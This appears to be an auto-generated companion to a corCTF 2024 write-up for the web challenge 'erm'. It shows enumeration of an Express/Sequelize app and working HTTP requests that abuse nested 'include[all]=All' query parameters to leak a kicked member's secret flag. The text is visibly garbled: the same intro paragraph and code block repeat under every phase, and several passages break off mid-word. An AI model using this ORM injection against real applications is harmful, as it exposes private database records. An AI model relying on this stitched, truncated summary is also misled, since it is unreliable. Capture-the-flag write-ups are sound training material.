# erm

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F739FC15399C1957`
> Repository: siunam321/CTF-Writeups
> Original path: corCTF-2024/web/erm/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/corCTF-2024/web/erm/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** corCTF 2024
**Difficulty:** 

## Description

Solved by: @siunam Contributor: @colonneil, @obeidat. 56 solves / 249 points Author: @maple3142 Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Concept

Solved by: @siunam Contributor: @colonneil, @obeidat. 56 solves / 249 points Author: @maple3142 Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Objective

Reproduce the documented solution for erm and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

burpsuite, curl, file, docker, dig

## Phases

### enumeration: Enumeration

Index page: In here, we can read a typical CTF team website. Writeups page: In here, we can click on those categories below the "Writeups" header to filter out unwanted writeups. For example, I only want "web" category writeups: Burp Suite HTTP history: When we clicked on those category buttons, it'll send a GET request to /api/writeups with GET parameter where[category]. We can also read those writeups by clicking the title link: Members page: This page is just showing all the members in Crusad

```bash
┌[siunam♥Mercury]-(~/ctf/corCTF-2024/web/erm)-[2024.07.29|20:20:00(HKT)]
└> file erm.tar.gz
erm.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 112640
┌[siunam♥Mercury]-(~/ctf/corCTF-2024/web/erm)-[2024.07.29|20:20:01(HKT)]
└> tar xvzf erm.tar.gz
erm/
erm/package.json
erm/package-lock.json
erm/app.js
erm/db.js
erm/views/
erm/views/index.hbs
erm/views/members.hbs
erm/views/writeups.hbs
erm/views/writeup.hbs
erm/views/layout.hbs
erm/Dockerfile
```

**Expected:** const { Sequelize, DataTypes, Op } = require('sequelize');
[...]
const sequelize = new Sequelize({
    dialect: 'sqlite',
    storage: 'erm.db',
    logging: false
});
[...]
sequelize.sync().then(async () => {
    [...]
    // the forbidden member
    // banned for leaking our solve scripts
    const goroo = await Member.create({ username: "goroo", secret: <REDACTED_SECRET> || "<REDACTED_FLAG>", kicked: true });
    const web = await Category.findOne({ where: { name: "web" } });
    await goroo.addCategory(web);
    await web.addMember(goroo);
    [...]
});
...
const express = require("express");
const hbs = require("hbs");

const app = express();

const db = require("./db.js");
[...]
// catches async errors and forwards them to error handler
// https://stackoverflow.com/a/51391081
const wrap = fn => (req, res, next) => {
    return Promise
        .resolve(fn(req, res, next))
        .catch(next);
};
[...]
app.get("/api/members", wrap(async (req, res) => {
    res.json({ members: (await db.Member.findAll({ include: db.Category, where: { kicked: false } })).map(m => m.toJSON()) });
}));
...
┌[siunam♥Mercury]-(~/ctf/corCTF-2024/web/erm/erm)-[2024.07.29|21:08:52(HKT)]
└> docker buil

### enumeration: Enumeration (command 2)

Index page: In here, we can read a typical CTF team website. Writeups page: In here, we can click on those categories below the "Writeups" header to filter out unwanted writeups. For example, I only want "web" category writeups: Burp Suite HTTP history: When we clicked on those category buttons, it'll send a GET request to /api/writeups with GET parameter where[category]. We can also read those writeups by clicking the title link: Members page: This page is just showing all the members in Crusad

```javascript
const Category = sequelize.define('Category', {
    name: {
        type: DataTypes.STRING,
        primaryKey: true,
        allowNull: false,
    }
});
```

**Expected:** const { Sequelize, DataTypes, Op } = require('sequelize');
[...]
const sequelize = new Sequelize({
    dialect: 'sqlite',
    storage: 'erm.db',
    logging: false
});
[...]
sequelize.sync().then(async () => {
    [...]
    // the forbidden member
    // banned for leaking our solve scripts
    const goroo = await Member.create({ username: "goroo", secret: <REDACTED_SECRET> || "<REDACTED_FLAG>", kicked: true });
    const web = await Category.findOne({ where: { name: "web" } });
    await goroo.addCategory(web);
    await web.addMember(goroo);
    [...]
});
...
const express = require("express");
const hbs = require("hbs");

const app = express();

const db = require("./db.js");
[...]
// catches async errors and forwards them to error handler
// https://stackoverflow.com/a/51391081
const wrap = fn => (req, res, next) => {
    return Promise
        .resolve(fn(req, res, next))
        .catch(next);
};
[...]
app.get("/api/members", wrap(async (req, res) => {
    res.json({ members: (await db.Member.findAll({ include: db.Category, where: { kicked: false } })).map(m => m.toJSON()) });
}));
...
┌[siunam♥Mercury]-(~/ctf/corCTF-2024/web/erm/erm)-[2024.07.29|21:08:52(HKT)]
└> docker buil

### enumeration: Enumeration (command 3)

Index page: In here, we can read a typical CTF team website. Writeups page: In here, we can click on those categories below the "Writeups" header to filter out unwanted writeups. For example, I only want "web" category writeups: Burp Suite HTTP history: When we clicked on those category buttons, it'll send a GET request to /api/writeups with GET parameter where[category]. We can also read those writeups by clicking the title link: Members page: This page is just showing all the members in Crusad

```javascript
const Member = sequelize.define('Member', {
    username: {
        type: DataTypes.STRING,
        primaryKey: true,
        allowNull: false,
    },
    secret: {
        type: DataTypes.STRING,
    },
    kicked: {
        type: DataTypes.BOOLEAN,
        defaultValue: false,
    }
});
```

**Expected:** const { Sequelize, DataTypes, Op } = require('sequelize');
[...]
const sequelize = new Sequelize({
    dialect: 'sqlite',
    storage: 'erm.db',
    logging: false
});
[...]
sequelize.sync().then(async () => {
    [...]
    // the forbidden member
    // banned for leaking our solve scripts
    const goroo = await Member.create({ username: "goroo", secret: <REDACTED_SECRET> || "<REDACTED_FLAG>", kicked: true });
    const web = await Category.findOne({ where: { name: "web" } });
    await goroo.addCategory(web);
    await web.addMember(goroo);
    [...]
});
...
const express = require("express");
const hbs = require("hbs");

const app = express();

const db = require("./db.js");
[...]
// catches async errors and forwards them to error handler
// https://stackoverflow.com/a/51391081
const wrap = fn => (req, res, next) => {
    return Promise
        .resolve(fn(req, res, next))
        .catch(next);
};
[...]
app.get("/api/members", wrap(async (req, res) => {
    res.json({ members: (await db.Member.findAll({ include: db.Category, where: { kicked: false } })).map(m => m.toJSON()) });
}));
...
┌[siunam♥Mercury]-(~/ctf/corCTF-2024/web/erm/erm)-[2024.07.29|21:08:52(HKT)]
└> docker buil

### exploitation: Exploitation

So, after the CTF ended, I found out that we can do nested eager loading based on this documentation: With that said, we can do nested eager loading with the following request: Nice! We now nest included table Category! if we do the same thing again, we'll leak member goroo's secret! Nice! Let's send the same request to the remote challenge instance and get the real flag! Flag: <REDACTED_FLAG>

```javascript
const users = await User.findAll({
  include: {
    model: Tool,
    as: 'Instruments',
    include: {
      model: Teacher,
      include: [
        /* etc */
      ],
    },
  },
});
console.log(JSON.stringify(users, null, 2));
```

### exploitation: Exploitation (command 2)

So, after the CTF ended, I found out that we can do nested eager loading based on this documentation: With that said, we can do nested eager loading with the following request: Nice! We now nest included table Category! if we do the same thing again, we'll leak member goroo's secret! Nice! Let's send the same request to the remote challenge instance and get the real flag! Flag: <REDACTED_FLAG>

Documented artifact:
GET /api/writeups?include[all]=All&include[include][all]=All HTTP/1.1
Host: localhost

### exploitation: Exploitation (command 3)

So, after the CTF ended, I found out that we can do nested eager loading based on this documentation: With that said, we can do nested eager loading with the following request: Nice! We now nest included table Category! if we do the same thing again, we'll leak member goroo's secret! Nice! Let's send the same request to the remote challenge instance and get the real flag! Flag: <REDACTED_FLAG>

Documented artifact:
GET /api/writeups?include[all]=All&include[include][all]=All&include[include][include][all]=All HTTP/1.1
Host: localhost

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `corCTF-2024/web/erm/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/corCTF-2024/web/erm/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
